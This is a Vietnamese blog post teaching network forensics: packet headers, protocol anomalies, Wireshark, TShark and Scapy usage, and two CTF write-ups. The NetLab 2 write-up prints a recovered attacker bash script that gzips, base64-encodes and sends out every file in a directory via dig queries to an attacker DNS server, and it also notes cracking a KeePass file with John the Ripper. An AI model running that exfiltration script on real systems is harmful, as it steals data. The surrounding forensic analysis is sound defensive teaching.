---
title: "Network Forensics — Phân tích gói tin, giao thức & công cụ thực chiến"
date: 2026-02-20T20:00:00+07:00
categories: ["KMA Projects"]
tags: ["Network Forensics", "Digital Forensics", "Blue Team", "Wireshark", "TShark", "Scapy"]
description: "Tổng hợp kiến thức nền tảng và thực hành Network Forensics: giải phẫu gói tin qua Hex View, phân tích giao thức (ICMP, TCP/UDP, DNS, HTTP/S, SMB, FTP), nhận diện Tunneling và bộ lệnh thực chiến Wireshark, TShark, Scapy."
---

## 1. Cấu trúc gói tin & cách đọc Hex View theo mô hình OSI / TCP-IP

![Mô hình OSI và TCP/IP trong phân tích gói tin mạng](images/01-net.webp)

Khi mở một file `.pcap` trong Wireshark, mỗi gói tin (packet) được đóng gói theo dạng **lồng lớp từ ngoài vào trong** (từ tầng thấp lên tầng cao của mô hình OSI/TCP-IP). Quan sát cửa sổ **Hex View**, dữ liệu không phải là một chuỗi byte ngẫu nhiên mà là biểu diễn trực tiếp của từng lớp Header nối tiếp nhau:

| Thứ tự byte trong Hex View | Lớp / Header | Độ dài | Trường nhận diện quan trọng nhất |
| :--- | :--- | :---: | :--- |
| Byte `0 – 13` | **Ethernet Header (Layer 2)** | `14 bytes` | `EtherType` (2 byte cuối): `0x0800` = IPv4, `0x0806` = ARP, `0x86DD` = IPv6 |
| Từ byte `14` | **IPv4 Header (Layer 3)** | Tối thiểu `20 bytes` | `Protocol`: `1` = ICMP, `6` = TCP, `17` = UDP |
| Sau IP Header | **TCP / UDP Header (Layer 4)** | TCP `20–60 bytes` / UDP `8 bytes` | `Source/Dest Port`, `Flags` (`SYN`, `ACK`, `FIN`, `RST`, `PSH`), `Data Offset` |
| Phần còn lại | **Payload (Layer 7)** | Tùy dữ liệu | Dữ liệu ứng dụng thực tế (HTTP, DNS, TLS, SMB, FTP...) |

### Chi tiết các trường cốt lõi khi soi gói tin

- **Ethernet Header (Layer 2 — 14 bytes đầu)**:
  - **Destination MAC (6 bytes)**: Địa chỉ MAC thiết bị nhận.
  - **Source MAC (6 bytes)**: Địa chỉ MAC thiết bị gửi.
  - **EtherType (2 bytes)**: Cho biết giao thức Layer 3 bên trong (ví dụ `08 00` là IPv4).
- **IPv4 Header (Layer 3 — tối thiểu 20 bytes)**:
  - **Version & IHL**: Phiên bản IP (`4`) và độ dài IP Header (thường `0x45` → `5 × 4 = 20 bytes`).
  - **Total Length**: Tổng kích thước gói IP (Header + Payload).
  - **Identification, Flags (`DF`, `MF`) & Fragment Offset**: Dùng để ghép lại gói tin khi bị phân mảnh (IP Fragmentation).
  - **TTL (Time To Live)**: Số hop tối đa trước khi gói tin bị hủy (cũng giúp ước đoán OS: Linux thường `64`, Windows `128`).
  - **Protocol**: Giao thức tầng 4 (`TCP = 6`, `UDP = 17`, `ICMP = 1`).
  - **Source IP / Destination IP**: Địa chỉ IP nguồn và đích.
- **TCP Header (Layer 4 — 20 đến 60 bytes)**:
  - **Source Port / Destination Port**: Cổng dịch vụ gửi và nhận.
  - **Sequence Number & Acknowledgment Number**: Đánh số thứ tự và xác nhận dữ liệu để ghép lại đúng luồng.
  - **Data Offset**: Cho biết độ dài TCP Header để xác định điểm bắt đầu của Payload.
  - **Flags (`SYN`, `ACK`, `FIN`, `RST`, `PSH`, `URG`)**: Phản ánh trạng thái kết nối (thiết lập, truyền dữ liệu, đóng hoặc bị từ chối).
  - **Window Size & Checksum**: Kiểm soát luồng và kiểm tra toàn vẹn.
- **Payload (Layer 7)**: Phần dữ liệu thực tế mà ứng dụng trao đổi (HTTP request/response, truy vấn DNS, phiên TLS...).

---

## 2. Các giao thức cốt lõi & dấu hiệu bất thường (SOC / DFIR)

### 2.1. ICMP (Internet Control Message Protocol)
Dùng để kiểm tra kết nối (`ping`, `traceroute`) và thông báo lỗi định tuyến.

- **Cấu trúc bản tin**: `Type (8 bit)` · `Code (8 bit)` · `Checksum (16 bit)` · `Extended Header (32 bit)` · `Data/Payload`.
- **Các cặp Type / Code hay gặp nhất khi phân tích PCAP**:
  - **Echo Request (`Type 8, Code 0`)** & **Echo Reply (`Type 0, Code 0`)**: Gói tin Ping đi và về.
  - **Destination Unreachable (`Type 3`)**:
    - `Code 0` (*Net Unreachable*): Không tìm thấy mạng đích.
    - `Code 1` (*Host Unreachable*): Không tới được máy đích.
    - `Code 3` (*Port Unreachable*): Cổng UDP đích đang đóng (dấu hiệu điển hình khi bị UDP Flood hoặc UDP Port Scan).

![Các cặp Type và Code phổ biến của giao thức ICMP](images/02-net.webp)

- **Dấu hiệu bất thường**: Bình thường phần `Data` của gói Ping chỉ chứa chuỗi đệm lặp cố định (ví dụ `abcdef...`). Nếu thấy Payload mang chuỗi base64, câu lệnh hoặc kích thước bất thường → khả năng cao là **ICMP Tunneling / Data Exfiltration** vượt tường lửa.

### 2.2. TCP & UDP (Transport Layer)

#### A. TCP (Transmission Control Protocol)
Giao thức hướng kết nối, đảm bảo dữ liệu đến đúng thứ tự và không mất mát.

- **Thiết lập kết nối (3-way Handshake)**:
  1. **SYN**: Client gửi yêu cầu kết nối kèm số thứ tự khởi tạo (ISN).
  2. **SYN-ACK**: Server xác nhận và gửi lại ISN của mình.
  3. **ACK**: Client xác nhận lần cuối → phiên kết nối chính thức được thiết lập.

![Sơ đồ bắt tay 3 bước TCP 3-way Handshake](images/03-net.webp)

- **Đóng kết nối TCP (4-way Termination)**: Vì TCP hoạt động song công toàn phần (Full-duplex), mỗi bên đóng luồng gửi riêng của mình lần lượt qua cặp `FIN` → `ACK` từ cả 2 phía (hoặc ngắt đột ngột bằng cờ `RST`).

> **Mở rộng — Phân biệt với WPA2 4-way Handshake (`EAPOL-Key`) trên mạng Wi-Fi:**  
> Khi phân tích file `.pcap` bắt sóng Wi-Fi (802.11), khái niệm "4-way Handshake" lại dùng để chỉ quy trình trao đổi khóa mã hóa giữa **Client** và **Access Point (AP)** — đây chính là 4 gói tin mà công cụ crack Wi-Fi (như `aircrack-ng` / `hashcat`) cần bắt được:

![Quy trình bắt tay 4 bước WPA2 EAPOL-Key giữa Client và Access Point](images/04-net.webp)

1. **EAPOL-Key Message 1**: AP gửi số ngẫu nhiên **ANonce** cho Client. Client kết hợp mật khẩu mạng (PMK) + ANonce + SNonce để tự tính khóa phiên **PTK**.
2. **EAPOL-Key Message 2**: Client gửi **SNonce** kèm mã kiểm tra toàn vẹn **MIC** về cho AP để AP tự tính ra **PTK** tương ứng.
3. **EAPOL-Key Message 3**: AP gửi khóa nhóm **GTK** (đã mã hóa) cùng **MIC** xác thực; cả 2 bên cài đặt cặp khóa PTK/GTK.
4. **EAPOL-Key Message 4**: Client gửi bản tin xác nhận **ACK** hoàn tất → cổng kết nối được mở (*Port authorized*), toàn bộ lưu lượng từ đây được mã hóa.

#### B. UDP (User Datagram Protocol) & So sánh Header
UDP là giao thức không kết nối, ưu tiên tốc độ thấp độ trễ (DNS, VoIP, Livestream, Game) và không đảm bảo thứ tự gói tin.

| Đặc điểm | TCP | UDP |
| :--- | :--- | :--- |
| **Kích thước Header** | `20 – 60 bytes` | Cố định `8 bytes` |
| **Độ tin cậy / Luồng** | Cao (bắt tay, ACK, truyền lại gói mất) | Không kiểm soát luồng, gửi là xong |
| **Tấn công đặc trưng** | **SYN Flood**, **ACK Flood** làm treo bảng kết nối | **UDP Flood**, **UDP Amplification** (DNS/NTP/SSDP) khuếch đại DDoS |

### 2.3. DNS (Domain Name System)
Hệ thống phân giải tên miền sang địa chỉ IP. Cấu trúc gói gồm `Transaction ID` (khớp cặp truy vấn/phản hồi), `Flags` và `Queries / Answers`.

- **Các bản ghi cần nhớ**: `A` (IPv4), `AAAA` (IPv6), `CNAME` (bí danh), `TXT` (chuỗi văn bản — rất hay bị lợi dụng để giấu payload hoặc C2 command).
- **Dấu hiệu bất thường**:
  - **DNS Exfiltration**: Subdomain dài bất thường, chứa chuỗi hex/base32/base64 lặp liên tục gửi tới một tên miền lạ.
  - **Fast Flux**: Một tên miền đổi IP liên tục với TTL cực ngắn để né chặn máy chủ C2.

### 2.4. HTTP & HTTPS (Application Layer)
- **Request Methods phổ biến**: `GET` (lấy tài nguyên), `POST` (gửi dữ liệu / upload / đăng nhập), `HEAD` (chỉ lấy header).
- **Nhóm mã trạng thái (Status Code)**: `2xx` (Thành công, ví dụ `200 OK`), `3xx` (Chuyển hướng `301/302`), `4xx` (Lỗi phía client `401/403/404`), `5xx` (Lỗi máy chủ `500/502/503`).
- **SSL/TLS Handshake**: Quá trình trao đổi chứng chỉ số (Certificate) và thống nhất Session Key trước khi dữ liệu HTTPS được mã hóa.
- **Dấu hiệu bất thường**: Một IP gửi hàng trăm/nghìn `GET` tới các đường dẫn ngẫu nhiên trả về `404` liên tiếp (Scanning / Directory Fuzzing), hoặc dùng `User-Agent` của tool tự động (`sqlmap`, `gobuster`, `python-requests`).

### 2.5. SMB (Server Message Block)
Giao thức chia sẻ file và máy in trong mạng nội bộ (cổng `445`). Phiên bản SMB 3.x hỗ trợ mã hóa và **SMB Signing** chống nghe lén / relay.

- **Liên hệ tấn công thực tế**: Lỗ hổng **EternalBlue (MS17-010)** trên SMBv1 từng bị mã độc tống tiền **WannaCry** khai thác để tự lây lan khắp mạng LAN.
- **Dấu hiệu bất thường**: Một máy trạm nhân viên đột ngột mở kết nối SMB hàng loạt tới nhiều máy chủ nội bộ (đặc biệt ngoài giờ hành chính) → dấu hiệu điển hình của **Lateral Movement** (di chuyển ngang).

### 2.6. FTP (File Transfer Protocol)
Giao thức truyền file cũ chạy trên cổng `21` (điều khiển) và `20` (dữ liệu).
- **Rủi ro lớn nhất**: Mặc định truyền **Cleartext** — toàn bộ `USER`, `PASS` và nội dung file đều đọc được trực tiếp bằng *Follow TCP Stream* trên Wireshark.

---

## 3. Thực hành phân tích Wireshark & nhận diện Tunneling

### 3.1. Kiểm tra TCP 3-way Handshake trên file PCAP mẫu
Sử dụng bộ lọc hiển thị (Display Filter) trên Wireshark để kiểm tra từng bước bắt tay TCP:

1. **Lọc gói khởi tạo `SYN`:**
   ```text
   tcp.flags.syn == 1 && tcp.flags.ack == 0
   ```

![Lọc gói TCP SYN khởi tạo kết nối trên Wireshark](images/05-net.webp)

2. **Lọc gói phản hồi `SYN, ACK` từ Server:**
   ```text
   tcp.flags.syn == 1 && tcp.flags.ack == 1
   ```

![Lọc gói TCP SYN-ACK phản hồi từ server trên Wireshark](images/06-net.webp)

3. **Kiểm tra hoàn tất bằng gói `ACK` cuối cùng:**

![Hoàn tất 3-way Handshake trên Wireshark](images/07-net.webp)

Quan sát PCAP cho thấy máy client `192.168.214.130` chủ động kết nối tới các máy chủ bên ngoài qua cổng `443`, mỗi luồng đều có đủ bộ 3 bước `SYN` → `SYN, ACK` → `ACK` (không có hiện tượng gửi tràn `SYN` không phản hồi):

```text
Client (192.168.214.130)                         Server (34.160.xxx.xxx)
        |                                                |
  (1)   | -------------------- SYN --------------------> |
        |                                                |
  (2)   | <---------------- SYN, ACK ------------------- |
        |                                                |
  (3)   | -------------------- ACK --------------------> |
```

### 3.2. Lọc lưu lượng truy vấn DNS
Để chỉ xem các gói **DNS Query** (loại bỏ phản hồi) trên Wireshark:
```text
dns.flags.response == 0
```

![Lọc các gói tin DNS Query bằng dns.flags.response == 0](images/08-net.webp)

![Chi tiết gói tin truy vấn DNS trong Wireshark](images/09-net.webp)

### 3.3. Nhận diện 3 kỹ thuật Tunneling phổ biến

**Tunneling** là kỹ thuật đóng gói dữ liệu của một giao thức bên trong giao thức khác (thường là các giao thức ít bị tường lửa chặn) để tuồn dữ liệu ra ngoài hoặc duy trì kênh C2:

| Kỹ thuật | Cơ chế hoạt động | Dấu hiệu phát hiện trong PCAP / SOC |
| :--- | :--- | :--- |
| **DNS Tunneling** | Giấu dữ liệu mã hóa vào tên miền con (subdomain) hoặc bản ghi `TXT`, `MX`, `CNAME`. | Tần suất truy vấn DNS tăng đột biến từ 1 host; tên miền cực dài, entropy cao; nhiều bản ghi `TXT`. |
| **ICMP Tunneling** | Chèn dữ liệu/lệnh điều khiển vào trường `Payload` của gói `Echo Request / Reply`. | Số lượng gói ICMP bất thường; kích thước gói lớn hơn hẳn chuẩn mặc định (`32–64 bytes`); payload không phải chuỗi đệm lặp. |
| **HTTP Tunneling** | Lợi dụng phương thức `HTTP CONNECT` qua Proxy để bọc lưu lượng SSH/Telnet bên trong. | Phiên HTTP kéo dài bất thường; xuất hiện `CONNECT` tới các cổng lạ ngoài `80`/`443`. |

**Hướng phòng chống**: Triển khai **DPI (Deep Packet Inspection)** trên tường lửa thế hệ mới (NGFW), đặt cảnh báo ngưỡng bất thường về tần suất/kích thước gói DNS & ICMP, và chặn tên miền C2 qua DNS Firewall / Threat Intelligence.

---

## 4. Bộ công cụ thực chiến: Wireshark, TShark & Scapy

### 4.1. Wireshark — 4 tính năng phải thuộc lòng
1. **Display Filters nâng cao**: Thu hẹp phạm vi tìm kiếm nhanh bằng toán tử logic, ví dụ:
   - `http.request.method == "POST"` — lọc các request gửi form/upload dữ liệu.
   - `tcp.flags.syn == 1 && tcp.flags.ack == 0` — lọc các kết nối TCP mới khởi tạo.
   - `dns && !(dns.qry.type == 1)` — tìm các truy vấn DNS không phải bản ghi `A` thông thường.
2. **Follow TCP / UDP / HTTP Stream**: Chuột phải gói tin → **Follow → TCP Stream** để đọc trọn vẹn đoạn hội thoại hoặc payload thay vì soi từng gói rời rạc.
3. **Export Objects**: Vào **File → Export Objects** (`HTTP`, `SMB`, `TFTP`, `FTP-DATA`...) để trích xuất thẳng file ảnh, tài liệu hoặc mã độc `.exe` từng đi qua mạng.
4. **Statistics & Conversations**: Vào **Statistics → Protocol Hierarchy** để xem tỷ lệ giao thức, và **Statistics → Conversations** để phát hiện cặp IP nào trao đổi nhiều dữ liệu nhất.

### 4.2. TShark — Xử lý PCAP tốc độ cao qua dòng lệnh
Tài liệu chuẩn: [tshark(1) Man Page](https://www.wireshark.org/docs/man-pages/tshark.html). TShark cực kỳ hiệu quả khi file `.pcap` nặng hàng trăm MB hoặc cần viết script trích xuất dữ liệu hàng loạt:

```bash
# 1. Cắt riêng lưu lượng HTTP ra file PCAP mới
tshark -r input.pcap -Y "http" -w output_http.pcap

# 2. Trích xuất IP nguồn, tên miền và URI của mọi HTTP Request (kèm dòng tiêu đề)
tshark -r capture.pcap -Y "http.request" -T fields -E header=y \
  -e ip.src -e http.host -e http.request.uri

# 3. Trích xuất payload thô từ các gói TCP SYN (ví dụ bài lab netlab5)
tshark -r netlab5.pcap -Y "tcp.flags.syn == 1" -T fields -e tcp.payload

# 4. Đếm số gói TCP gửi đến cổng 80 trong file PCAP
tshark -r netlab.pcap -Y "tcp.dstport == 80" | wc -l
```

### 4.3. Scapy (Python) — Tự động hóa phân tích & tạo gói tin
Tài liệu chuẩn: [Scapy Documentation](https://scapy.readthedocs.io/en/latest/). Khi TShark chưa đủ linh hoạt để giải mã payload tùy biến trong bài CTF hoặc điều tra mã độc, **Scapy** cho phép thao tác từng byte bằng Python:

```python
from scapy.all import rdpcap, IP, TCP, ICMP, sr1

# 1. Đọc file PCAP và thống kê các gói TCP gửi tới cổng 80
packets = rdpcap("netlab.pcap")
http_pkts = [p for p in packets if p.haslayer(IP) and p.haslayer(TCP) and p[TCP].dport == 80]
print(f"Tổng số gói TCP tới port 80: {len(http_pkts)}")
if http_pkts:
    http_pkts[0].show()  # Hiển thị chi tiết từng lớp Header

# 2. Chủ động tạo và gửi 1 gói ICMP Ping tới 8.8.8.8
packet = IP(dst="8.8.8.8") / ICMP()
reply = sr1(packet, timeout=2, verbose=False)
if reply:
    reply.show()
else:
    print("No reply received")
```

---

## 5. Thực hành CTF (Network Forensics)

### 5.1. NetLab 2 — Khôi phục dữ liệu từ DNS Exfiltration

**Đề bài**: Hệ thống nghi ngờ bị kẻ tấn công đánh cắp dữ liệu nội bộ dù đã được bảo vệ cẩn thận. Phân tích file `netlab2.pcap` để tìm cách dữ liệu bị tuồn ra ngoài và khôi phục bằng chứng.

#### Bước 1: Khoanh vùng luồng bất thường qua Statistics → Conversations
Mở file `netlab2.pcap` trên Wireshark:

![Mở file netlab2.pcap trên Wireshark](images/10-netlab2-01.webp)

Vào **Statistics → Conversations → IPv4**, sắp xếp theo số lượng gói tin giảm dần:

![Thống kê Conversations cho thấy luồng bất thường giữa 192.168.127.137 và 10.2.32.72](images/11-netlab2-02.webp)

Dễ dàng thấy cặp IP **`192.168.127.137` → `10.2.32.72`** chiếm lượng gói tin áp đảo — phần lớn là truy vấn **DNS (UDP/53)** với các subdomain dài giống chuỗi mã hóa:

![Hàng loạt truy vấn DNS chứa chuỗi mã hóa gửi tới 10.2.32.72](images/12-netlab2-03.webp)

#### Bước 2: Tìm cơ chế mã hóa qua lưu lượng ngoài DNS
Thử giải mã Base64 trực tiếp một vài truy vấn DNS chưa ra kết quả rõ ràng. Ta lọc bỏ DNS bằng Display Filter `!dns` để xem kẻ tấn công đã chạy lệnh gì trước khi xả dữ liệu:

![Lọc lưu lượng không phải DNS (!dns) để tìm manh mối](images/13-netlab2-04.webp)

12 gói đầu tiên giữa đúng 2 IP khả nghi là lưu lượng **TCP / HTTP**. Dùng **Follow HTTP/TCP Stream**, ta thu được trọn vẹn đoạn script đánh cắp dữ liệu:

![Follow Stream phát hiện lưu lượng HTTP giữa hai IP](images/14-netlab2-05.webp)

![Đoạn Bash script thực hiện nén và tuồn dữ liệu qua DNS](images/15-netlab2-06.webp)

```bash
for f in $(ls .); do
  s=4; b=50; c=0;
  for r in $(for i in $(gzip -c $f | base64 -w0 | sed "s/.\{$b\}/&\n/g"); do
    if [[ "$c" -lt "$s" ]]; then
      echo -ne "$i-."; c=$((c+1));
    else
      echo -ne "\n$i-."; c=1;
    fi;
  done); do
    dig +tries=1 +timeout=1 +noidnin +noidnout @10.2.32.72 \
      $(echo -ne $r$(echo $f | base58) | tr "+" "}" | tr "/" "{") +short;
  done;
done
```

**Giải thích cơ chế của đoạn script**:
- Nén từng tệp bằng `gzip -c $f`, mã hóa `base64 -w0`, cắt nhỏ mỗi `50` ký tự kèm dấu `-` và `.` để hợp lệ thành các nhãn tên miền.
- Đổi ký tự `+` → `}`, `/` → `{`, gắn hậu tố là **tên tệp đã mã hóa Base58**, rồi gửi truy vấn `dig` về máy chủ DNS của kẻ tấn công tại `10.2.32.72`.

#### Bước 3: Viết script Python (Scapy) khôi phục tệp & mở khóa KeePass
Từ quy trình đảo ngược ở trên, ta dùng **Scapy** đọc toàn bộ DNS Query trong `netlab2.pcap`, gom dữ liệu theo từng hậu tố tên tệp, hoàn nguyên Base64 + giải nén `gzip`:

```python
import os, base64, gzip, base58
from scapy.all import rdpcap, DNS, DNSQR

def extract_files(pcap, out_dir="recovered_files"):
    os.makedirs(out_dir, exist_ok=True)
    packets = rdpcap(pcap)
    files = {}

    # 1. Thu thập dữ liệu từ các DNS Query
    for pkt in packets:
        if pkt.haslayer(DNS) and pkt[DNS].qr == 0 and pkt.haslayer(DNSQR):
            qname = pkt[DNSQR].qname.decode(errors="ignore").strip(".")
            if "." not in qname:
                continue
            data, suffix = qname.rsplit(".", 1)
            data = data.replace("-", "").replace("}", "+").replace("{", "/")
            files.setdefault(suffix, "")
            files[suffix] += data

    # 2. Giải mã tên file (Base58) và nội dung (Base64 + Gzip)
    for suffix, b64_data in files.items():
        try:
            name = base58.b58decode(suffix).decode(errors="ignore")
            name = "".join(c for c in name if c.isalnum() or c in "._-")
            if not name:
                continue
            b64_data += "=" * (-len(b64_data) % 4)
            content = gzip.decompress(base64.b64decode(b64_data))
            path = os.path.join(out_dir, name)
            with open(path, "wb") as f:
                f.write(content)
            print(f"[+] Khôi phục thành công: {path}")
        except Exception:
            continue

extract_files("netlab2.pcap")
```

Kết quả khôi phục được nhiều ảnh cùng tệp cơ sở dữ liệu mật khẩu **`Flag.kdbx`**:

![Danh sách tệp khôi phục thành công từ DNS Exfiltration, bao gồm Flag.kdbx](images/16-netlab2-07.webp)

Tệp `Flag.kdbx` yêu cầu mật khẩu KeePass:

![KeePass yêu cầu mật khẩu khi mở Flag.kdbx](images/17-netlab2-08.webp)

Trích hash bằng `keepass2john` và bẻ khóa bằng **John the Ripper** thu được mật khẩu là **`iloveyou`**:

![Crack mật khẩu tệp Flag.kdbx bằng John the Ripper ra mật khẩu iloveyou](images/18-netlab2-09.webp)

Mở `Flag.kdbx` bằng mật khẩu vừa tìm được để lấy Flag:

![Mở thành công Flag.kdbx và thu được Flag](images/19-netlab2-10.webp)

*(Ngoài Scapy, bạn cũng có thể dùng TShark `tshark -r netlab2.pcap -Y "dns.flags.response == 0" -T fields -e dns.qry.name > dns_queries.txt` để trích danh sách truy vấn ra file văn bản trước khi xử lý.)*

![Kiểm thử trích xuất DNS queries bằng TShark](images/20-netlab2-11.webp)

```text
Flag{NetLab2_DNS_3xf1ltr4t10n_15_5t3al7hy}
```

---

### 5.2. NetLab 5 — Phân tích TCP SYN Flood & trích xuất Payload ẩn

**Đề bài**: Hệ thống bị quá tải và tê liệt nghi do tấn công DDoS. Phân tích `netlab5.pcap` để tìm bản chất cuộc tấn công và dữ liệu ẩn bên trong.

#### Bước 1: Xác định luồng tấn công một chiều
Mở `netlab5.pcap` và vào **Statistics → Conversations → IPv4**:

![Mở file netlab5.pcap trên Wireshark](images/21-netlab5-01.webp)

![Conversations cho thấy luồng 1 chiều 330 gói từ 192.52.12.51 đến 192.168.134.52](images/22-netlab5-02.webp)

Dòng thứ 3 nổi bật với lưu lượng một chiều từ **`192.52.12.51` → `192.168.134.52`**: **330 gói chiều đi (`A → B`)** và **0 gói phản hồi (`B → A`)**. Lọc riêng IP này cho thấy một đợt **TCP SYN Flood** dồn vào cổng `80`:

![Lọc lưu lượng từ 192.52.12.51 xác nhận tấn công TCP SYN Flood vào cổng 80](images/23-netlab5-03.webp)

#### Bước 2: Phát hiện dữ liệu văn bản ẩn trong gói SYN
Theo chuẩn thông thường, gói TCP `SYN` khởi tạo kết nối không mang payload. Tuy nhiên khi soi vùng Hex/ASCII Dump bên dưới lại xuất hiện các đoạn chữ có nghĩa rải rác trên từng gói:

![Soi Hex Dump phát hiện chuỗi ASCII ẩn trong gói TCP SYN (1)](images/24-netlab5-04.webp)

![Soi Hex Dump phát hiện chuỗi ASCII ẩn trong gói TCP SYN (2)](images/25-netlab5-05.webp)

![Soi Hex Dump phát hiện chuỗi ASCII ẩn trong gói TCP SYN (3)](images/26-netlab5-06.webp)

#### Bước 3: Trích xuất toàn bộ Payload (2 cách: Scapy & TShark)

**Cách 1 — Dùng Python Scapy:**
```python
from scapy.all import rdpcap, IP, TCP, Raw

packets = rdpcap("netlab5.pcap")
for pkt in packets:
    if pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw):
        if pkt[IP].src == "192.52.12.51":
            data = pkt[Raw].load.decode("utf-8", errors="ignore")
            if data.strip():
                print(data)
```

Cuối đoạn văn bản trích xuất xuất hiện chuỗi Base64: `YWxlcnQoJ0ZsYWd7TmV0TGFiNV9TWU5fRkwwb2RfYjRuTjNkfScp`. Giải mã Base64 cho ra Flag:

![Giải mã Base64 thu được Flag của NetLab 5](images/27-netlab5-07.webp)

**Cách 2 — Dùng TShark trích nhanh hex payload rồi chuyển sang ASCII:**
```bash
tshark -r netlab5.pcap -Y "tcp.flags.syn == 1" -T fields -e tcp.payload
```

![Trích xuất tcp.payload của các gói SYN bằng TShark](images/28-netlab5-08.webp)

![Chuyển chuỗi Hex từ TShark sang ASCII và giải mã Base64](images/29-netlab5-09.webp)

```text
Flag{NetLab5_SYN_FL0od_b4nN3d}
```
